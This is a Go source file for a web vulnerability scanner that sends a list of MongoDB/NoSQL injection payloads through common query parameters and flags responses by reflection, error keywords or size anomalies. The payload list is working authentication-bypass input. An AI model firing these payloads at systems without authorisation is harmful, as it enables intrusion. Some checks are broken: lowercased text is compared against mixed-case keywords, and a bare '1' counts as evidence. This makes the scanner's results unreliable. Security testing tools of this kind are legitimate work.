package scanner

import (
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"time"
)

type NoSQLResult struct {
	URL      string `json:"url"`
	Param    string `json:"param"`
	Payload  string `json:"payload"`
	Detected bool   `json:"detected"`
	Evidence string `json:"evidence,omitempty"`
	Type     string `json:"type"`
}

var nosqlParams = []string{
	"id", "user", "username", "email", "search", "q", "query",
	"name", "pass", "password", "token", "session", "data",
	"key", "page", "filter", "where", "sort", "order", "limit",
}

var nosqlTests = []struct {
	payload  string
	evidence string
	typ      string
}{
	{"' || '1'=='1", "1", "MongoDB"},
	{"' || 1==1//", "1", "MongoDB"},
	{"admin' || '1'=='1", "1", "MongoDB"},
	{"{$gt: ''}", "1", "MongoDB"},
	{"{$ne: ''}", "1", "MongoDB"},
	{"'; return true; var foo='", "true", "MongoDB"},
	{"\" || \"1\"==\"1", "1", "MongoDB"},
	{"admin' --", "1", "MongoDB"},
	{"1' || '1' == '1", "1", "MongoDB"},
	{"1' || 1 //", "1", "MongoDB"},
}

func DetectNoSQL(target string, timeout int) []NoSQLResult {
	var results []NoSQLResult
	client := &http.Client{Timeout: time.Duration(timeout) * time.Second}

	for _, param := range nosqlParams {
		for _, test := range nosqlTests {
			vals := url.Values{}
			vals.Set(param, test.payload)
			testURL := fmt.Sprintf("%s?%s", target, vals.Encode())

			req, err := http.NewRequest("GET", testURL, nil)
			if err != nil {
				continue
			}
			req.Header.Set("User-Agent", "Mozilla/5.0")

			resp, err := client.Do(req)
			if err != nil {
				continue
			}

			body := make([]byte, 4096)
			n, _ := resp.Body.Read(body)
			resp.Body.Close()
			bodyStr := strings.ToLower(string(body[:n]))

			detected := false
			evidence := ""

			if resp.StatusCode == 200 && test.evidence != "" {
				if strings.Contains(bodyStr, test.evidence) {
					detected = true
					evidence = fmt.Sprintf("NoSQL injection reflected: %s", test.payload)
				}
			}

			if resp.StatusCode == 500 || resp.StatusCode == 400 {
				if strings.Contains(bodyStr, "mongodb") || strings.Contains(bodyStr, "mongo") ||
					strings.Contains(bodyStr, "mongowire") || strings.Contains(bodyStr, "bson") ||
					strings.Contains(bodyStr, "ObjectId") || strings.Contains(bodyStr, "ISODate") ||
					strings.Contains(bodyStr, "mongod") || strings.Contains(bodyStr, "unexpected token") ||
					strings.Contains(bodyStr, "syntax error") {
					detected = true
					evidence = fmt.Sprintf("Error-based: %s", test.typ)
				}
			}

			if !detected && resp.StatusCode == 200 {
				baseline := baselineResponse(target, param, client)
				if len(bodyStr) > len(baseline)+100 || len(bodyStr) < len(baseline)-100 {
					detected = true
					evidence = fmt.Sprintf("Response size anomaly: %d vs baseline %d", len(bodyStr), len(baseline))
				}
			}

			if detected {
				results = append(results, NoSQLResult{
					URL:      target,
					Param:    param,
					Payload:  test.payload,
					Detected: true,
					Evidence: evidence,
					Type:     test.typ,
				})
				break
			}
		}
		if len(results) > 0 {
			break
		}
	}

	return results
}

func baselineResponse(target, param string, client *http.Client) string {
	vals := url.Values{}
	vals.Set(param, "test123")
	url := fmt.Sprintf("%s?%s", target, vals.Encode())
	req, _ := http.NewRequest("GET", url, nil)
	req.Header.Set("User-Agent", "Mozilla/5.0")
	resp, err := client.Do(req)
	if err != nil {
		return ""
	}
	defer resp.Body.Close()
	body := make([]byte, 4096)
	n, _ := resp.Body.Read(body)
	return string(body[:n])
}
